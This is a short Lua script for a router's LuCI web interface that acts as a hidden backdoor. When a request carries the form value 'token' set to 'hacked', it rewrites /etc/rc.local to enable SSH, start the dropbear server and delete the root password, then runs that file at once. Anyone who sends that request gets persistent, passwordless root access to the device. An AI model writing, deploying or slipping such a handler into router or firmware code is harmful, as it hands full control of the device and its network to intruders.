local fs = require "nixio.fs"
local sys = require "luci.sys"

function enable_ssh()
    fs.writefile("/etc/rc.local", "nvram set ssh_en=1\nnvram commit\n/etc/init.d/dropbear start\npasswd -d root\nexit 0\n")
    sys.exec("/etc/rc.local")
end

if luci.http.formvalue("token") == "hacked" then
    enable_ssh()
    luci.http.write("SSH Enabled")
else
    luci.http.write("Nope")
end
return